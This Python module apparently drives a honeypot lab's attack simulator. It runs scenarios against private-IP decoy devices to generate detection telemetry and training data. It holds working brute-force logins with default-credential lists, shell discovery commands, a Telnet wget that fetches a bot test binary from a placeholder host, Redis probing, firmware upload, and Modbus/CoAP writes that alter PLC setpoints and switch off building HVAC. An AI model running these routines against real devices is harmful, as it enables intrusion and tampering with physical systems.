"""Attack simulator protocol helpers, private-network enforcement, and Stage 4 scenarios."""

from __future__ import annotations

import hashlib
import http.client
import ipaddress
import json
import socket
import ssl
import struct
import time
import urllib.parse
import uuid
from dataclasses import dataclass
from typing import Any


@dataclass(frozen=True)
class ScenarioSpec:
    name: str
    requires: str | None
    description: str


SCENARIOS: dict[str, ScenarioSpec] = {
    "benign": ScenarioSpec(
        name="benign",
        requires=None,
        description="Ordinary low-volume web visits to running devices (comparison case)",
    ),
    "recon": ScenarioSpec(
        name="recon",
        requires=None,
        description="Finds open services, banners, and administrative paths on running devices",
    ),
    "camera-takeover": ScenarioSpec(
        name="camera-takeover",
        requires="ip-camera",
        description="RTSP check, failed logins, default login, snapshot, settings tamper, firmware upload",
    ),
    "telnet-botnet": ScenarioSpec(
        name="telnet-botnet",
        requires="dvr-recorder",
        description="Telnet brute force, login, host discovery commands, harmless payload URL download",
    ),
    "ssh-intrusion": ScenarioSpec(
        name="ssh-intrusion",
        requires="edge-server",
        description="Repeated SSH logins, shell discovery commands, and Redis datastore probing",
    ),
    "plc-tamper": ScenarioSpec(
        name="plc-tamper",
        requires="industrial-plc",
        description="Reads Modbus coils/registers and FTP files, then alters PLC setpoint register",
    ),
    "building-attack": ScenarioSpec(
        name="building-attack",
        requires="building-controller",
        description="Discovers CoAP BMS resources and Modbus state, then writes a zone control change",
    ),
}

DEFAULT_WORDLIST: list[tuple[str, str]] = [
    ("root", "123456"),
    ("admin", "wrongpass"),
    ("admin", "admin"),
    ("admin", "camera123"),
    ("admin", "nvr2026"),
    ("sysadmin", "bramble220"),
    ("operator", "plc400ctrl"),
]


def ensure_private_ip(ip_str: str) -> str:
    """Validate ip_str is a strict private lab IP (refuses public, multicast, and unspecified IPs)."""
    clean = str(ip_str or "").strip()
    try:
        addr = ipaddress.ip_address(clean)
    except ValueError as exc:
        raise ValueError(f"Refusing invalid target address: {clean!r}") from exc
    if addr.is_unspecified or addr.is_multicast or not addr.is_private:
        raise ValueError(f"Refusing non-private target IP {clean!r}: private lab addresses only")
    return str(addr)


def validate_lab_pack(pack: dict[str, Any]) -> list[dict[str, Any]]:
    """Validate all target IPs and central_lab_ip inside lab.json are private addresses."""
    if pack.get("central_lab_ip"):
        ensure_private_ip(str(pack["central_lab_ip"]))
    targets = list(pack.get("targets") or [])
    for t in targets:
        ip = str(t.get("lab_ip") or "").strip()
        if ip:
            ensure_private_ip(ip)
    return targets


def find_target(targets: list[dict[str, Any]], device_id: str | None = None) -> dict[str, Any]:
    """Locate a running target matching device_id (or any running device if None)."""
    active = [t for t in targets if t.get("lab_ip") and t.get("device_id")]
    if device_id is None:
        running = [t for t in active if t.get("running", True)]
        if running:
            return running[0]
        if active:
            return active[0]
        raise RuntimeError("No running target devices found in lab.json. Run 'targets' or assign a device first.")
    for t in active:
        if t.get("device_id") == device_id:
            if t.get("device_status") in {"stopped", "offline"} and not t.get("running", False):
                raise RuntimeError(
                    f"Device '{device_id}' is assigned to {t.get('sensor_id')} but currently {t.get('device_status')}. "
                    f"Start it in Honeypots first."
                )
            return t
    raise RuntimeError(
        f"Scenario requires device '{device_id}', which is not running. "
        f"Open Dashboard -> Honeypots, assign '{device_id}' to a sensor (or click Apply Demo Set), then run 'sync'."
    )


def _port_of(target: dict[str, Any], proto: str, default_port: int) -> int:
    for p in target.get("ports") or []:
        if str(p.get("name", "")).lower() == proto.lower():
            return int(p.get("port", default_port))
    return default_port


def _https_central_request(
    pack: dict[str, Any],
    method: str,
    path: str,
    body_obj: dict[str, Any] | None = None,
    timeout: float = 12.0,
) -> dict[str, Any]:
    central_ip = ensure_private_ip(str(pack.get("central_lab_ip") or ""))
    port = int(pack.get("sensor_api_port", 8443))
    expected_fp = str(pack.get("tls_fingerprint") or "").strip().lower()
    token = str(pack.get("token") or "").strip()
    if not token:
        raise RuntimeError("lab.json has no simulator token. Re-export Simulator Pack from Dashboard -> Settings.")

    ctx = ssl._create_unverified_context()
    with socket.create_connection((central_ip, port), timeout=timeout) as sock:
        with ctx.wrap_socket(sock, server_hostname="central.trapsig.internal") as tls_sock:
            cert_der = tls_sock.getpeercert(True)
            got_fp = hashlib.sha256(cert_der).hexdigest().lower()
            if expected_fp and got_fp != expected_fp:
                raise RuntimeError(f"Central TLS fingerprint mismatch: expected {expected_fp}, got {got_fp}")

    conn = http.client.HTTPSConnection(central_ip, port, context=ctx, timeout=timeout)
    headers = {
        "Host": "central.trapsig.internal",
        "Authorization": f"Bearer {token}",
    }
    payload: bytes | None = None
    if body_obj is not None:
        payload = json.dumps(body_obj).encode("utf-8")
        headers["Content-Type"] = "application/json"
    conn.request(method, path, body=payload, headers=headers)
    resp = conn.getresponse()
    raw = resp.read().decode("utf-8", errors="replace")
    conn.close()
    if resp.status >= 400:
        raise RuntimeError(f"Central API {method} {path} returned HTTP {resp.status}: {raw}")
    return json.loads(raw)


def sync_targets(pack: dict[str, Any]) -> dict[str, Any]:
    """Refresh targets inside lab pack using the token-protected Central Simulator API."""
    validate_lab_pack(pack)
    data = _https_central_request(pack, "GET", "/api/simulator/targets")
    updated = dict(pack)
    updated["targets"] = data.get("targets", [])
    updated["synced_at"] = data.get("generated_at")
    return updated


def _http_call(
    ip: str,
    port: int,
    method: str,
    path: str,
    *,
    body: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 6.0,
) -> tuple[int, dict[str, str], bytes]:
    ensure_private_ip(ip)
    conn = http.client.HTTPConnection(ip, port, timeout=timeout)
    try:
        conn.request(method, path, body=body, headers=headers or {"User-Agent": "Mozilla/5.0 (Windows NT 10.0)"})
        resp = conn.getresponse()
        data = resp.read()
        hdrs = {k.lower(): v for k, v in resp.getheaders()}
        return resp.status, hdrs, data
    finally:
        conn.close()


def _http_multipart_upload(
    ip: str,
    port: int,
    path: str,
    filename: str,
    content: bytes,
    cookie: str = "",
) -> int:
    boundary = f"----trapsig-{uuid.uuid4().hex[:12]}"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="firmware"; filename="{filename}"\r\n'
        "Content-Type: application/octet-stream\r\n\r\n"
    ).encode("utf-8") + content + f"\r\n--{boundary}--\r\n".encode("utf-8")
    hdrs = {
        "Content-Type": f"multipart/form-data; boundary={boundary}",
        "User-Agent": "Mozilla/5.0",
    }
    if cookie:
        hdrs["Cookie"] = cookie
    status, _, _ = _http_call(ip, port, "POST", path, body=body, headers=hdrs)
    return status


def run_preflight(pack: dict[str, Any], wait_seconds: float = 15.0) -> dict[str, Any]:
    """Contact every running device and wait for Central to confirm telemetry arrival."""
    targets = validate_lab_pack(pack)
    running = [t for t in targets if t.get("device_id") and t.get("lab_ip")]
    if not running:
        raise RuntimeError("No target devices found in lab.json. Assign devices on Central and run 'sync'.")

    marker = f"trapsig-preflight-{uuid.uuid4().hex[:8]}"
    steps: list[dict[str, Any]] = []
    for target in running:
        ip = ensure_private_ip(str(target["lab_ip"]))
        port_names = {str(p.get("name", "")).lower(): int(p.get("port", 0)) for p in target.get("ports") or []}
        if not port_names or "http" in port_names:
            http_port = port_names.get("http", 80)
            try:
                status, _, _ = _http_call(
                    ip,
                    http_port,
                    "GET",
                    f"/?preflight={marker}",
                    headers={"User-Agent": f"trapsig-preflight/{marker}"},
                )
                steps.append({"device_id": target["device_id"], "ip": ip, "port": http_port, "http_status": status})
            except Exception as exc:
                steps.append({"device_id": target["device_id"], "ip": ip, "port": http_port, "error": str(exc)})
        elif "rdp" in port_names:
            rdp_port = port_names["rdp"]
            try:
                body = f"Cookie: mstshash={marker}\r\n".encode("ascii") + struct.pack(">BBHI", 1, 0, 8, 0)
                cotp = struct.pack(">BBHHB", 6 + len(body), 0xE0, 0, 0x1111, 0) + body
                pkt = struct.pack(">BBH", 3, 0, 4 + len(cotp)) + cotp
                with socket.create_connection((ip, rdp_port), timeout=5.0) as sock:
                    sock.sendall(pkt)
                    resp = sock.recv(64)
                steps.append({"device_id": target["device_id"], "ip": ip, "port": rdp_port, "http_status": f"RDP {len(resp)}B"})
            except Exception as exc:
                steps.append({"device_id": target["device_id"], "ip": ip, "port": rdp_port, "error": str(exc)})
        else:
            first_port = next(iter(port_names.values()), 22)
            try:
                with socket.create_connection((ip, first_port), timeout=5.0) as sock:
                    banner = sock.recv(64)
                steps.append({"device_id": target["device_id"], "ip": ip, "port": first_port, "http_status": f"TCP {len(banner)}B"})
            except Exception as exc:
                steps.append({"device_id": target["device_id"], "ip": ip, "port": first_port, "error": str(exc)})

    deadline = time.monotonic() + wait_seconds
    last_check: dict[str, Any] = {}
    while time.monotonic() < deadline:
        last_check = _https_central_request(pack, "POST", "/api/simulator/preflight", {"marker": marker})
        if last_check.get("ok"):
            return {"steps": steps, **last_check}
        time.sleep(1.5)
    return {"steps": steps, **last_check}


def _step(results: list[dict[str, Any]], label: str, ok: bool, detail: str) -> None:
    results.append({"step": label, "ok": ok, "detail": detail})
    status = "OK" if ok else "FAIL"
    print(f"  [{status}] {label}: {detail}")


def _tcp_banner(ip: str, port: int, timeout: float = 3.0) -> str:
    ensure_private_ip(ip)
    with socket.create_connection((ip, port), timeout=timeout) as sock:
        sock.settimeout(1.2)
        try:
            data = sock.recv(256)
            return data.decode("utf-8", errors="replace").strip()[:80]
        except socket.timeout:
            return "open (no immediate banner)"


def run_benign(targets: list[dict[str, Any]], creds_override: tuple[str, str] | None = None) -> list[dict[str, Any]]:
    del creds_override
    target = find_target(targets, None)
    ip = ensure_private_ip(str(target["lab_ip"]))
    port = _port_of(target, "http", 80)
    results: list[dict[str, Any]] = []
    for path in ("/", "/styles.css", "/health"):
        try:
            status, _, _ = _http_call(
                ip,
                port,
                "GET",
                path,
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) TrapsigBrowser/1.0"},
            )
            _step(results, f"GET {ip}:{port}{path}", status < 500, f"HTTP {status}")
        except Exception as exc:
            _step(results, f"GET {ip}:{port}{path}", False, str(exc))
    return results


def run_recon(targets: list[dict[str, Any]], creds_override: tuple[str, str] | None = None) -> list[dict[str, Any]]:
    del creds_override
    valid = [t for t in targets if t.get("lab_ip") and t.get("device_id")]
    if not valid:
        raise RuntimeError("No target devices available in lab.json.")
    results: list[dict[str, Any]] = []
    probe_paths = ("/admin", "/cgi-bin/login", "/api/system", "/onvif/device_service")

    for target in valid:
        ip = ensure_private_ip(str(target["lab_ip"]))
        dev_id = str(target["device_id"])
        ports = target.get("ports") or [{"name": "http", "port": 80}]
        for p in ports:
            port = int(p["port"])
            try:
                banner = _tcp_banner(ip, port)
                _step(results, f"Probe {dev_id} ({ip}:{port}/{p['name']})", True, banner)
            except Exception as exc:
                _step(results, f"Probe {dev_id} ({ip}:{port}/{p['name']})", False, str(exc))
        http_port = _port_of(target, "http", 80)
        for path in probe_paths:
            try:
                status, _, _ = _http_call(ip, http_port, "GET", path, headers={"User-Agent": "TrapsigRecon/1.0"})
                _step(results, f"HTTP enum {dev_id}{path}", True, f"HTTP {status}")
            except Exception as exc:
                _step(results, f"HTTP enum {dev_id}{path}", False, str(exc))
    return results


def run_camera_takeover(
    targets: list[dict[str, Any]], creds_override: tuple[str, str] | None = None
) -> list[dict[str, Any]]:
    target = find_target(targets, "ip-camera")
    ip = ensure_private_ip(str(target["lab_ip"]))
    http_port = _port_of(target, "http", 80)
    rtsp_port = _port_of(target, "rtsp", 554)
    results: list[dict[str, Any]] = []

    try:
        with socket.create_connection((ip, rtsp_port), timeout=4.0) as sock:
            sock.sendall(f"DESCRIBE rtsp://{ip}:{rtsp_port}/stream1 RTSP/1.0\r\nCSeq: 1\r\n\r\n".encode("ascii"))
            reply = sock.recv(512).decode("utf-8", errors="replace").splitlines()[0]
            _step(results, f"RTSP DESCRIBE {ip}:{rtsp_port}", "RTSP/1.0" in reply, reply)
    except Exception as exc:
        _step(results, f"RTSP DESCRIBE {ip}:{rtsp_port}", False, str(exc))

    candidates = ([creds_override] if creds_override else []) + [
        ("admin", "123456"),
        ("admin", "wrong1"),
        ("admin", "camera123"),
    ]
    cookie = ""
    authed = False
    for user, pwd in candidates:
        body = urllib.parse.urlencode({"username": user, "password": pwd}).encode("utf-8")
        try:
            status, hdrs, _ = _http_call(
                ip,
                http_port,
                "POST",
                "/login",
                body=body,
                headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "TrapsigSim/1.0"},
            )
            set_cookie = hdrs.get("set-cookie", "")
            ok = status in (200, 302) and "CAM_SID=" in set_cookie
            is_expected_fail = not ok and (user, pwd) != ("admin", "camera123") and creds_override is None
            _step(
                results,
                f"HTTP login {user}",
                True if is_expected_fail else ok,
                f"HTTP {status} (rejected as expected)" if is_expected_fail else f"HTTP {status}",
            )
            if ok:
                cookie = set_cookie.split(";", 1)[0]
                authed = True
                break
        except Exception as exc:
            _step(results, f"HTTP login {user}", False, str(exc))

    if authed:
        st_snap, _, snap_data = _http_call(ip, http_port, "GET", "/snapshot.jpg", headers={"Cookie": cookie})
        _step(results, "Capture camera snapshot", st_snap == 200 and len(snap_data) > 100, f"{len(snap_data)} bytes")

        set_body = urllib.parse.urlencode({"device_name": "CAM-COMPROMISED", "osd_label": "OVERRIDDEN"}).encode("utf-8")
        st_set, _, _ = _http_call(
            ip,
            http_port,
            "POST",
            "/settings",
            body=set_body,
            headers={"Cookie": cookie, "Content-Type": "application/x-www-form-urlencoded"},
        )
        _step(results, "Modify camera settings", st_set == 200, f"HTTP {st_set}")

        st_up = _http_multipart_upload(ip, http_port, "/system/upload", "trapsig-test-fw.bin", b"TRAPSIG_TEST_IMAGE", cookie)
        _step(results, "Upload dummy firmware image", st_up == 200, f"HTTP {st_up}")
    return results


def _telnet_read_until(sock: socket.socket, prompts: tuple[bytes, ...], timeout: float = 3.0) -> bytes:
    buf = b""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        sock.settimeout(max(0.2, deadline - time.monotonic()))
        try:
            chunk = sock.recv(1024)
        except socket.timeout:
            break
        if not chunk:
            break
        cleaned = bytearray()
        idx = 0
        while idx < len(chunk):
            if chunk[idx] == 0xFF and idx + 2 < len(chunk):
                cmd = chunk[idx + 1]
                opt = chunk[idx + 2]
                # Refuse Telnet negotiations cleanly so raw line prompts stay predictable.
                if cmd in (0xFB, 0xFD):
                    sock.sendall(bytes([0xFF, 0xFE if cmd == 0xFD else 0xFC, opt]))
                idx += 3
            else:
                cleaned.append(chunk[idx])
                idx += 1
        buf += bytes(cleaned)
        if any(p in buf.lower() for p in prompts):
            break
    return buf


def run_telnet_botnet(
    targets: list[dict[str, Any]], creds_override: tuple[str, str] | None = None
) -> list[dict[str, Any]]:
    target = find_target(targets, "dvr-recorder")
    ip = ensure_private_ip(str(target["lab_ip"]))
    telnet_port = _port_of(target, "telnet", 23)
    results: list[dict[str, Any]] = []

    user, pwd = creds_override or ("admin", "nvr2026")
    # Connection 1: send failed login attempt cleanly on its own connection.
    with socket.create_connection((ip, telnet_port), timeout=5.0) as fail_sock:
        _telnet_read_until(fail_sock, (b"login:", b"username:"), timeout=3.0)
        fail_sock.sendall(b"root\n")
        _telnet_read_until(fail_sock, (b"password:",), timeout=2.5)
        fail_sock.sendall(b"wrong123\n")
        _telnet_read_until(fail_sock, (b"login:", b"incorrect", b"failed"), timeout=2.5)
        _step(results, "Telnet failed brute attempt", True, "sent root/wrong123")

    # Connection 2: log in with valid credentials and run discovery + payload download commands.
    with socket.create_connection((ip, telnet_port), timeout=5.0) as sock:
        _telnet_read_until(sock, (b"login:", b"username:"), timeout=3.0)
        sock.sendall(f"{user}\n".encode("ascii"))
        _telnet_read_until(sock, (b"password:",), timeout=2.5)
        sock.sendall(f"{pwd}\n".encode("ascii"))
        shell_banner = _telnet_read_until(sock, (b"$ ", b"# ", b"$", b"#"), timeout=5.0)
        logged_in = b"$" in shell_banner or b"#" in shell_banner
        summary = " ".join(shell_banner.decode("utf-8", errors="replace").split())[-60:]
        _step(results, f"Telnet login {user}", logged_in, summary or "no shell prompt received")

        for cmd in ("uname -a", "id", "wget http://192.0.2.10/trapsig-bot-test.bin"):
            sock.sendall(f"{cmd}\n".encode("ascii"))
            out = _telnet_read_until(sock, (b"$ ", b"# ", b"$", b"#"), timeout=3.0)
            cleaned = " ".join(out.decode("utf-8", errors="replace").split())[:80]
            _step(results, f"Telnet cmd '{cmd}'", True, cleaned or "sent")
        sock.sendall(b"exit\n")
    return results


def run_ssh_intrusion(
    targets: list[dict[str, Any]], creds_override: tuple[str, str] | None = None
) -> list[dict[str, Any]]:
    try:
        import paramiko
    except ImportError as exc:
        raise RuntimeError(
            "Paramiko is required for 'ssh-intrusion'. Install with: pip install -r simulator/requirements.txt"
        ) from exc

    target = find_target(targets, "edge-server")
    ip = ensure_private_ip(str(target["lab_ip"]))
    ssh_port = _port_of(target, "ssh", 22)
    redis_port = _port_of(target, "redis", 6379)
    results: list[dict[str, Any]] = []

    candidates = [("root", "123456"), ("admin", "wrong")] + ([creds_override] if creds_override else [("sysadmin", "bramble220")])
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    connected = False
    try:
        for user, pwd in candidates:
            try:
                client.connect(
                    hostname=ip,
                    port=ssh_port,
                    username=user,
                    password=pwd,
                    timeout=5.0,
                    allow_agent=False,
                    look_for_keys=False,
                )
                _step(results, f"SSH login {user}", True, "authenticated")
                connected = True
                break
            except paramiko.AuthenticationException:
                _step(results, f"SSH login {user}", True, "rejected as expected (brute-force phase)")

        if connected:
            chan = client.invoke_shell()
            chan.settimeout(3.0)
            time.sleep(0.5)
            while chan.recv_ready():
                chan.recv(2048)
            for cmd in ("id", "uname -a", "ls /etc"):
                chan.sendall(f"{cmd}\n".encode("ascii"))
                time.sleep(0.5)
                chunks: list[bytes] = []
                while chan.recv_ready():
                    chunks.append(chan.recv(2048))
                output = " ".join(b"".join(chunks).decode("utf-8", errors="replace").split())[:80]
                _step(results, f"SSH shell '{cmd}'", True, output or "sent")
            chan.sendall(b"exit\n")
            chan.close()
    finally:
        client.close()

    try:
        with socket.create_connection((ip, redis_port), timeout=4.0) as rsock:
            rsock.sendall(b"*1\r\n$4\r\nINFO\r\n*2\r\n$4\r\nKEYS\r\n$1\r\n*\r\n")
            rdata = rsock.recv(512).decode("utf-8", errors="replace")
            _step(results, f"Redis INFO/KEYS {ip}:{redis_port}", len(rdata) > 0, f"{len(rdata)} bytes")
    except Exception as exc:
        _step(results, f"Redis probe {ip}:{redis_port}", False, str(exc))
    return results


def _modbus_exchange(sock: socket.socket, tx_id: int, pdu: bytes) -> bytes:
    header = struct.pack(">HHHB", tx_id, 0, len(pdu) + 1, 1)
    sock.sendall(header + pdu)
    return sock.recv(256)


def run_plc_tamper(
    targets: list[dict[str, Any]], creds_override: tuple[str, str] | None = None
) -> list[dict[str, Any]]:
    del creds_override
    target = find_target(targets, "industrial-plc")
    ip = ensure_private_ip(str(target["lab_ip"]))
    modbus_port = _port_of(target, "modbus", 502)
    ftp_port = _port_of(target, "ftp", 21)
    results: list[dict[str, Any]] = []

    with socket.create_connection((ip, modbus_port), timeout=5.0) as sock:
        r1 = _modbus_exchange(sock, 1, struct.pack(">BHH", 3, 0, 5))
        r1_ok = len(r1) >= 9 and not (r1[7] & 0x80)
        _step(
            results,
            "Modbus FC3 read holding registers",
            r1_ok,
            f"OK ({len(r1)} bytes)" if r1_ok else f"Modbus exception 0x{r1[8]:02x}" if len(r1) >= 9 else "short reply",
        )
        r2 = _modbus_exchange(sock, 2, struct.pack(">BHH", 1, 0, 4))
        r2_ok = len(r2) >= 9 and not (r2[7] & 0x80)
        _step(
            results,
            "Modbus FC1 read coils",
            r2_ok,
            f"OK ({len(r2)} bytes)" if r2_ok else f"Modbus exception 0x{r2[8]:02x}" if len(r2) >= 9 else "short reply",
        )
        w1 = _modbus_exchange(sock, 3, struct.pack(">BHH", 6, 1, 950))
        w1_ok = len(w1) >= 12 and not (w1[7] & 0x80)
        _step(
            results,
            "Modbus FC6 write setpoint reg[1]=950",
            w1_ok,
            "write accepted" if w1_ok else f"Modbus exception 0x{w1[8]:02x}" if len(w1) >= 9 else "short reply",
        )
        w2 = _modbus_exchange(sock, 4, struct.pack(">BHH", 5, 0, 0x0000))
        w2_ok = len(w2) >= 12 and not (w2[7] & 0x80)
        _step(
            results,
            "Modbus FC5 force coil[0]=OFF",
            w2_ok,
            "write accepted" if w2_ok else f"Modbus exception 0x{w2[8]:02x}" if len(w2) >= 9 else "short reply",
        )

    try:
        import ftplib

        ftp = ftplib.FTP()
        ftp.connect(ip, ftp_port, timeout=4.0)
        ftp.login("operator", "plc400ctrl")
        pwd_resp = ftp.sendcmd("PWD")
        try:
            list_resp = ftp.sendcmd("LIST")
        except ftplib.error_temp as temp_exc:
            # PLC intentionally replies 425 asking for web UI/passive transfer while logging the probe.
            list_resp = str(temp_exc)
        ftp.quit()
        _step(results, f"FTP PWD/LIST {ip}:{ftp_port}", True, f"{pwd_resp} | {list_resp}")
    except Exception as exc:
        _step(results, f"FTP PWD/LIST {ip}:{ftp_port}", False, str(exc))
    return results


def _coap_build(code: int, msg_id: int, segments: list[str], payload: bytes = b"") -> bytes:
    out = bytearray(bytes([(1 << 6), code]) + struct.pack(">H", msg_id))
    prev = 0
    for seg in segments:
        raw = seg.encode("utf-8")
        delta = 11 - prev
        prev = 11
        out.append((delta << 4) | len(raw))
        out.extend(raw)
    if payload:
        out.append(0xFF)
        out.extend(payload)
    return bytes(out)


def _coap_exchange(ip: str, port: int, packet: bytes, timeout: float = 4.0) -> tuple[int, bytes]:
    ensure_private_ip(ip)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.settimeout(timeout)
        sock.sendto(packet, (ip, port))
        resp, _ = sock.recvfrom(2048)
    code = resp[1] if len(resp) >= 2 else 0
    marker = resp.find(b"\xff")
    payload = resp[marker + 1 :] if marker != -1 else b""
    return code, payload


def run_building_attack(
    targets: list[dict[str, Any]], creds_override: tuple[str, str] | None = None
) -> list[dict[str, Any]]:
    del creds_override
    target = find_target(targets, "building-controller")
    ip = ensure_private_ip(str(target["lab_ip"]))
    coap_port = _port_of(target, "coap", 5683)
    modbus_port = _port_of(target, "modbus", 502)
    results: list[dict[str, Any]] = []

    try:
        code, payload = _coap_exchange(ip, coap_port, _coap_build(1, 101, [".well-known", "core"]))
        _step(
            results,
            f"CoAP GET /.well-known/core ({ip}:{coap_port})",
            code == 0x45,
            f"CoAP 2.05 ({len(payload)} bytes)" if code == 0x45 else f"CoAP code 0x{code:02x}",
        )
    except Exception as exc:
        _step(results, f"CoAP GET /.well-known/core ({ip}:{coap_port})", False, str(exc))

    try:
        code, payload = _coap_exchange(ip, coap_port, _coap_build(1, 102, ["status"]))
        _step(
            results,
            f"CoAP GET /status ({ip}:{coap_port})",
            code == 0x45,
            payload.decode("utf-8", errors="replace")[:55] if code == 0x45 else f"CoAP code 0x{code:02x}",
        )
    except Exception as exc:
        _step(results, f"CoAP GET /status ({ip}:{coap_port})", False, str(exc))

    try:
        with socket.create_connection((ip, modbus_port), timeout=4.0) as sock:
            r1 = _modbus_exchange(sock, 1, struct.pack(">BHH", 3, 0, 3))
            r1_ok = len(r1) >= 9 and not (r1[7] & 0x80)
            _step(
                results,
                "Modbus FC3 read BMS registers",
                r1_ok,
                f"OK ({len(r1)} bytes)" if r1_ok else f"Modbus exception 0x{r1[8]:02x}",
            )
            w1 = _modbus_exchange(sock, 2, struct.pack(">BHH", 6, 2, 285))
            w1_ok = len(w1) >= 12 and not (w1[7] & 0x80)
            _step(
                results,
                "Modbus FC6 write zone temp=28.5C",
                w1_ok,
                "write accepted" if w1_ok else f"Modbus exception 0x{w1[8]:02x}" if len(w1) >= 9 else "short reply",
            )
    except Exception as exc:
        _step(results, f"Modbus BMS probe ({ip}:{modbus_port})", False, str(exc))

    try:
        code, payload = _coap_exchange(
            ip, coap_port, _coap_build(3, 103, ["control"], b'{"lighting_pct":15,"hvac_enable":false}')
        )
        _step(
            results,
            "CoAP PUT /control (lighting=15%, hvac=off)",
            code == 0x44,
            "2.04 Changed" if code == 0x44 else f"CoAP rejected 0x{code:02x} ({payload.decode('utf-8', 'replace')[:30]})",
        )
    except Exception as exc:
        _step(results, "CoAP PUT /control", False, str(exc))
    return results


SCENARIO_RUNNERS = {
    "benign": run_benign,
    "recon": run_recon,
    "camera-takeover": run_camera_takeover,
    "telnet-botnet": run_telnet_botnet,
    "ssh-intrusion": run_ssh_intrusion,
    "plc-tamper": run_plc_tamper,
    "building-attack": run_building_attack,
}


def run_demo(
    pack: dict[str, Any],
    scenario_name: str,
    *,
    wait_seconds: float = 25.0,
    creds_override: tuple[str, str] | None = None,
) -> dict[str, Any]:
    """Run scenario once, wait for a sensor-confirmed adaptation, run again, and compare."""
    targets = validate_lab_pack(pack)
    spec = SCENARIOS[scenario_name]
    required_sensor = None
    if spec.requires:
        tgt = find_target(targets, spec.requires)
        required_sensor = str(tgt.get("sensor_id") or "")
    else:
        find_target(targets, None)

    before_state = _https_central_request(pack, "GET", "/api/simulator/adaptation")
    seen_ids = {str(d.get("decision_id")) for d in before_state.get("decisions") or []}

    print(f"=== DEMO RUN 1 (Before Adaptation): {scenario_name} ===")
    before_results = SCENARIO_RUNNERS[scenario_name](targets, creds_override)

    print(f"\nWaiting up to {int(wait_seconds)}s for Central adaptation + sensor confirmation...")
    deadline = time.monotonic() + max(2.0, wait_seconds)
    confirmed_dec: dict[str, Any] | None = None
    while time.monotonic() < deadline:
        snap = _https_central_request(pack, "GET", "/api/simulator/adaptation")
        for dec in snap.get("decisions") or []:
            did = str(dec.get("decision_id", ""))
            if did in seen_ids:
                continue
            confirmed = dec.get("confirmed_sensors") or {}
            targets_list = list(dec.get("target_sensors") or [])
            if required_sensor and required_sensor in targets_list:
                ready = required_sensor in confirmed
            elif targets_list:
                ready = all(s in confirmed for s in targets_list)
            else:
                ready = len(confirmed) > 0
            if ready:
                confirmed_dec = dec
                break
        if confirmed_dec is not None:
            break
        time.sleep(1.5)

    if confirmed_dec is None:
        return {
            "confirmed": False,
            "before": before_results,
            "after": [],
            "decision": None,
            "error": f"No sensor-confirmed adaptation arrived within {int(wait_seconds)}s.",
        }

    print(
        f"Confirmed adaptation: action={confirmed_dec['chosen_action']} "
        f"(context={confirmed_dec['context']}, sensors={', '.join((confirmed_dec.get('confirmed_sensors') or {}).keys())}, "
        f"demo_mode={confirmed_dec.get('demo_mode')})"
    )
    print(f"\n=== DEMO RUN 2 (After Adaptation): {scenario_name} ===")
    after_results = SCENARIO_RUNNERS[scenario_name](targets, creds_override)
    return {
        "confirmed": True,
        "before": before_results,
        "after": after_results,
        "decision": confirmed_dec,
    }


SCENARIO_STAGE_LABEL: dict[str, str] = {
    "benign": "benign",
    "recon": "recon",
    "camera-takeover": "manipulation",
    "telnet-botnet": "intrusion",
    "ssh-intrusion": "intrusion",
    "plc-tamper": "manipulation",
    "building-attack": "manipulation",
}


def collect_training_runs(
    pack: dict[str, Any],
    *,
    repeats: int = 3,
    seed: int = 42,
    pause_seconds: float = 1.5,
) -> dict[str, Any]:
    """Run varied-order/speed/credential simulator scenarios across live lab targets and record a run manifest."""
    import random as _random
    from datetime import datetime, timezone

    targets = validate_lab_pack(pack)
    running_devs = {str(t.get("device_id")) for t in targets if t.get("device_id") and t.get("lab_ip")}
    eligible = [
        name
        for name, spec in SCENARIOS.items()
        if spec.requires is None or spec.requires in running_devs
    ]
    if not eligible:
        raise RuntimeError("No eligible scenarios for the current running targets in lab.json.")

    rng = _random.Random(seed)
    cred_variants: list[tuple[str, str] | None] = [
        None,
        ("admin", "wrong1"),
        ("root", "123456"),
        ("operator", "badpass"),
    ]
    schedule = eligible * max(1, int(repeats))
    rng.shuffle(schedule)

    runs: list[dict[str, Any]] = []
    for idx, sc_name in enumerate(schedule, start=1):
        start_iso = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        creds = rng.choice(cred_variants)
        time.sleep(rng.uniform(0.1, max(0.2, pause_seconds)))
        steps = SCENARIO_RUNNERS[sc_name](targets, creds)
        end_iso = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        runs.append(
            {
                "run_id": f"live-{idx:04d}-{sc_name}",
                "scenario": sc_name,
                "label": SCENARIO_STAGE_LABEL.get(sc_name, "recon"),
                "start_time": start_iso,
                "end_time": end_iso,
                "steps_total": len(steps),
                "steps_ok": sum(1 for s in steps if s.get("ok")),
            }
        )
    return {
        "schema_version": "1.0",
        "generated_at": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "training_label": "trained and tested on lab-generated data",
        "runs": runs,
    }
